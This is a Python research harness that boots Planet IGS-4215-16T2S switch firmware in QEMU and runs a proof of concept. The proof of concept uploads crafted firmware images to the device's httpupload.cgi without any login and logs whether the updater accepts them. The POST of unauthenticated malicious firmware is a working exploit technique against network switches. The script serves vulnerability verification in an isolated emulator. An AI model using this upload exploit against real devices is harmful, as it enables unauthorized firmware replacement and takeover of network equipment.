#!/usr/bin/env python3
"""B11-22 Level-1 emulation: boot the Planet IGS-4215-16T2S userland in qemu-system-mips (Malta) and run the PoC.

The vendor kernel (Realtek RTL8380 switch SoC, Linux 2.6.19) cannot run on the Malta machine, so the firmware's
own initramfs (verbatim, including its device nodes) plus an add-on archive is booted with the Debian mipseb
Malta kernel. The add-on holds the expanded /sqfs and /modsqfs trees (taken from the firmware's own
sqfs.img / modsqfs.img), the two NIC driver modules and a few lab scripts under /lab. Everything else -
/init, /etc/rc, busybox, boa, httpupload.cgi, polld, handler, libsal - is the vendor's unmodified code.

PoC (from the host, through the 127.0.0.1:<port> -> guest:80 forward, no cookie / no login):
  POST /cgi-bin/httpupload.cgi  multipart file =  evil_badcrc.bix / evil_badmagic.bix / evil.bix / orig.bix
The firmware's Boa stores the upload in /tmp/tmp_vmlinux.bix and runs its CGI, whose only gate is
libsal!sal_sys_fwImageCrc32_check. The result files of the vendor updater are read back over the serial console.

usage: run_l1.py <workdir> <outdir>        workdir layout: x/initramfs.cpio, x/rootfs/{sqfs,modsqfs}, tftp/*.bix
"""
import gzip, hashlib, os, shlex, signal, shutil, socket, subprocess as sp, sys, threading, time
from http.client import HTTPConnection

W, OUT = os.path.abspath(sys.argv[1]), os.path.abspath(sys.argv[2])
KERNEL = os.path.expanduser("~/datasets/kernels/mipseb/vmlinux-4.19.0-21-4kc-malta")
MODS = os.path.expanduser("~/datasets/kernels/mipseb/modules")
HERE = os.path.dirname(os.path.abspath(__file__))
GUEST_IP = "192.168.1.254"
# (label, file, mode): "auto" = polld runs "handler -f fwupgrade" itself (the device's real chain);
# "manual" = polld is stopped first and the firmware's handler is run from the console so its output is visible
CASES = [("1_badcrc", "evil_badcrc.bix", "auto"), ("2_badmagic", "evil_badmagic.bix", "auto"),
         ("3_evil", "evil.bix", "auto"), ("4_evil_manual", "evil.bix", "manual"), ("5_orig", "orig.bix", "manual")]
# B11_BOA_ARGS: command line of the firmware's Boa. Default = the shipped /etc/boa.conf (as in the Codex baseline).
# " -c /home/" is the line polld itself runs on the device ("boa -c /home/ %s &", polld .rodata 0x18d38).
BOA_ARGS = os.environ.get("B11_BOA_ARGS", "-c /etc")
if os.environ.get("B11_CASES"):                                   # e.g. "1_badcrc:evil_badcrc.bix:auto,..."
    CASES = [tuple(c.split(":")) for c in os.environ["B11_CASES"].split(",")]
T0 = time.time()


def newc(root):
    """Append-only newc CPIO archive of a directory tree (dirs, files, symlinks; uid/gid 0), standard library only."""
    out, ino = bytearray(), 700

    def rec(name, mode, data):
        nonlocal ino
        ino += 1
        out.extend(b"070701" + b"".join(b"%08X" % f for f in (ino, mode, 0, 0, 1, 0, len(data), 0, 0, 0, 0, len(name) + 1, 0)))
        out.extend(name.encode() + b"\0")
        out.extend(b"\0" * (-len(out) % 4))
        out.extend(data)
        out.extend(b"\0" * (-len(out) % 4))

    for d, dirs, files in os.walk(root):
        dirs.sort()
        rel = os.path.relpath(d, root)
        if rel != ".":
            rec(rel, 0o040755, b"")
        for f in sorted(files):
            p, name = os.path.join(d, f), os.path.relpath(os.path.join(d, f), root)
            st = os.lstat(p)
            if os.path.islink(p):
                rec(name, 0o120777, os.readlink(p).encode())
            else:
                rec(name, 0o100000 | (st.st_mode & 0o777), open(p, "rb").read())
    out.extend(b"070701" + b"0" * 104 + b"0000000B" + b"0" * 12 + b"TRAILER!!!\0")
    out.extend(b"\0" * (-len(out) % 512))
    return bytes(out)


def log(msg):
    line = "+%6.1fs %s" % (time.time() - T0, msg)
    print(line, flush=True)
    open(os.path.join(OUT, "run.txt"), "a").write(line + "\n")


def build_initramfs():
    ov = os.path.join(W, "overlay")
    shutil.rmtree(ov, ignore_errors=True)
    lab = os.path.join(ov, "lab")
    os.makedirs(lab)
    for src, dst in (("lab-init.sh", "init"), ("lab-observe.sh", "observe"), ("lab-state.sh", "state.sh"),
                     ("lab-clean.sh", "clean.sh"), ("lab-manual.sh", "manual.sh")):
        text = open(os.path.join(HERE, src)).read().replace("/bin/boa -c /etc ", "/bin/boa %s " % BOA_ARGS)
        open(os.path.join(lab, dst), "w").write(text)
        os.chmod(os.path.join(lab, dst), 0o755)                    # rdinit must be executable
    for f in ("mii.ko", "pcnet32.ko"):
        shutil.copy(os.path.join(MODS, f), lab)
    for d in ("sqfs", "modsqfs"):                                  # pre-expanded trees of the firmware's own images
        shutil.copytree(os.path.join(W, "x", "rootfs", d), os.path.join(ov, d), symlinks=True)
    listing = newc(ov)
    base = open(os.path.join(W, "x", "initramfs.cpio"), "rb").read()
    open(os.path.join(W, "malta.cpio"), "wb").write(base + listing)
    with open(os.path.join(W, "malta.cpio"), "rb") as fi, gzip.GzipFile(os.path.join(W, "malta.cpio.gz"), "wb", compresslevel=1, mtime=0) as fo:
        shutil.copyfileobj(fi, fo)
    log("firmware Boa command line: /bin/boa %s" % BOA_ARGS)
    log("initramfs: vendor CPIO %d bytes + /lab,/sqfs,/modsqfs add-on %d bytes -> malta.cpio.gz %d bytes" % (
        len(base), len(listing), os.path.getsize(os.path.join(W, "malta.cpio.gz"))))


def multipart(files, fields=()):
    b = "---------------------------13881732191352603000248645663"
    body = bytearray()
    for name, filename, data in files:
        body += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\nContent-Type: application/octet-stream\r\n\r\n"
                 % (b, name, filename)).encode() + data + b"\r\n"
    for name, value in fields:
        body += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n" % (b, name, value)).encode()
    body += ("--%s--\r\n" % b).encode()
    return bytes(body), "multipart/form-data; boundary=%s" % b


class VM:
    def __init__(self):
        self.console = bytearray()
        self.proc = None

    def reader(self):
        while True:
            chunk = self.proc.stdout.read1(4096)
            if not chunk:
                break
            self.console.extend(chunk)
            self.flog.write(chunk)
            self.flog.flush()

    def wait(self, marker, limit, start=0):
        end = time.time() + limit
        while time.time() < end and self.proc.poll() is None:
            if self.console.find(marker, start) >= 0:
                return True
            time.sleep(0.5)
        return False

    def cmd(self, line, tag, limit=90):
        """Type one command into the firmware's serial console shell; wait for its tag (the echoed command
        line shows TAGn_"OK", only the real output shows TAGn_OK)."""
        start = len(self.console)
        self.proc.stdin.write(("%s; echo TAG%s_\"OK\"\n" % (line, tag)).encode())
        self.proc.stdin.flush()
        ok = self.wait(("TAG%s_OK" % tag).encode(), limit, start)
        log("guest command %r -> %s" % (line, "done" if ok else "TIMEOUT"))
        return ok


def http(port, method, path, body=None, ctype=None, timeout=240):
    conn = HTTPConnection("127.0.0.1", port, timeout=timeout)
    hdrs = {"Host": GUEST_IP, "Connection": "close"}
    if ctype:
        hdrs["Content-Type"] = ctype
    conn.request(method, path, body=body, headers=hdrs)
    r = conn.getresponse()
    data = r.read()
    conn.close()
    return r.status, dict(r.getheaders()), data


def main():
    signal.signal(signal.SIGTERM, lambda *_: sys.exit(143))          # let the finally block stop the VM
    os.makedirs(OUT, exist_ok=True)
    open(os.path.join(OUT, "run.txt"), "w").close()
    build_initramfs()
    with socket.socket() as s:                                      # free host port for 127.0.0.1:<port> -> guest :80
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    cmd = ["qemu-system-mips", "-M", "malta", "-cpu", "24Kf", "-accel", "tcg,thread=single", "-m", "256M", "-smp", "1",
           "-display", "none", "-monitor", "none", "-serial", "stdio", "-no-reboot", "-kernel", KERNEL,
           "-initrd", os.path.join(W, "malta.cpio.gz"),
           "-append", "console=ttyS0,115200 rdinit=/lab/init rootfstype=ramfs loglevel=7 panic=1",
           "-nic", "user,model=pcnet,restrict=on,net=192.168.1.0/24,host=192.168.1.2,hostfwd=tcp:127.0.0.1:%d-%s:80" % (port, GUEST_IP),
           "-pidfile", os.path.join(W, "malta.pid")]
    vm = VM()
    open(os.path.join(OUT, "qemu.cmd"), "w").write(shlex.join(cmd) + "\n")
    log("qemu: " + shlex.join(cmd))
    vm.flog = open(os.path.join(OUT, "console.log"), "wb")
    err = open(os.path.join(OUT, "qemu.stderr"), "wb")
    vm.proc = sp.Popen(cmd, cwd=W, stdin=sp.PIPE, stdout=sp.PIPE, stderr=err)
    threading.Thread(target=vm.reader, daemon=True).start()
    log("qemu pid %d, http://127.0.0.1:%d -> guest %s:80" % (vm.proc.pid, port, GUEST_IP))
    try:
        if not vm.wait(b"=== RC READY ===", 180):
            log("FATAL: boot marker not reached")
            return
        time.sleep(5)
        time.sleep(2)
        for label, path in (("index", "/"), ("login", "/cgi-bin/dispatcher.cgi?cmd=0")):
            for attempt in range(12):                              # Boa may still be reading its config
                try:
                    st, hd, data = http(port, "GET", path, timeout=30)
                    break
                except OSError as e:                               # noqa: BLE001
                    st, hd, data, err = 0, {}, b"", e
                    time.sleep(5)
            open(os.path.join(OUT, "http_%s.bin" % label), "wb").write(data)
            log("GET %s -> %s, %d bytes, Server: %s" % (path, st or repr(err), len(data), hd.get("Server")))
            if not st:
                vm.cmd("ifconfig; netstat -lntu; cat /tmp/boa.out", "d0", limit=40)
                vm.cmd("wget -O /tmp/wget.out http://127.0.0.1/; echo wget rc=$?; cat /tmp/wget.out", "d1", limit=60)
                try:
                    s0 = socket.create_connection(("127.0.0.1", port), timeout=20)   # raw HTTP/1.0 request
                    s0.sendall(b"GET / HTTP/1.0\r\n\r\n")
                    raw = b""
                    while True:
                        c = s0.recv(65536)
                        if not c:
                            break
                        raw += c
                    log("raw GET / HTTP/1.0 -> %d bytes: %r" % (len(raw), raw[:120]))
                    open(os.path.join(OUT, "http_index_raw.bin"), "wb").write(raw)
                    st = 200 if raw.startswith(b"HTTP/") else 0
                except OSError as e:                               # noqa: BLE001
                    log("raw GET failed: %r" % e)
        n = 0
        for label, fname, mode in CASES:
            data = open(os.path.join(W, "tftp", fname), "rb").read()
            body, ctype = multipart([("file", fname, data)], [("Upload", "Upgrade")])
            n += 1
            if mode == "manual":
                vm.cmd("killall polld", "k%d" % n)
            vm.cmd("sh /lab/clean.sh", "c%d" % n)
            log("POST /cgi-bin/httpupload.cgi  file=%s (%d bytes, md5 %s) - no cookie, no Authorization header" % (
                fname, len(data), hashlib.md5(data).hexdigest()))
            t = time.time()
            try:
                st, hd, resp = http(port, "POST", "/cgi-bin/httpupload.cgi", body, ctype)
            except Exception as e:                                  # noqa: BLE001
                st, hd, resp = 0, {}, ("EXC %r" % e).encode()
            open(os.path.join(OUT, "http_%s.bin" % label), "wb").write(
                ("HTTP/1.1 %d\r\n%s\r\n" % (st, "".join("%s: %s\r\n" % kv for kv in hd.items()))).encode() + resp)
            text = resp.decode("latin1")
            verdict = next((s for s in ("Image Signature Error", "Image CRC32 Error", "Invalid firmware image",
                                        "Image Header CRC32 Error", "Another image is already processing", "401 Unauthorized",
                                        "502 Bad Gateway") if s in text), "(no status text)")
            log("  -> HTTP %d, %d bytes response in %.1fs, body says: %r%s" % (
                st, len(resp), time.time() - t, verdict, "   (same reply as for the genuine vendor image = image accepted)" if verdict == "502 Bad Gateway" else ""))
            if not vm.cmd("sh /lab/state.sh %s" % label, "s%d" % n):
                continue
            if mode == "manual":
                vm.cmd("sh /lab/manual.sh", "m%d" % n, limit=200)
                vm.cmd("sh /lab/state.sh %s_after" % label, "a%d" % n)
            else:
                time.sleep(22)                                      # polld -> "handler -f fwupgrade" (sleeps 10 s first)
                vm.cmd("sh /lab/state.sh %s_after" % label, "a%d" % n)
        log("PoC sequence finished")
    finally:
        if vm.proc.poll() is None:
            vm.proc.terminate()
            try:
                vm.proc.wait(timeout=10)
            except sp.TimeoutExpired:
                vm.proc.kill()
                vm.proc.wait()
        vm.flog.close()
        err.close()
        log("QEMU exit %s, console %d bytes" % (vm.proc.returncode, len(vm.console)))


if __name__ == "__main__":
    main()
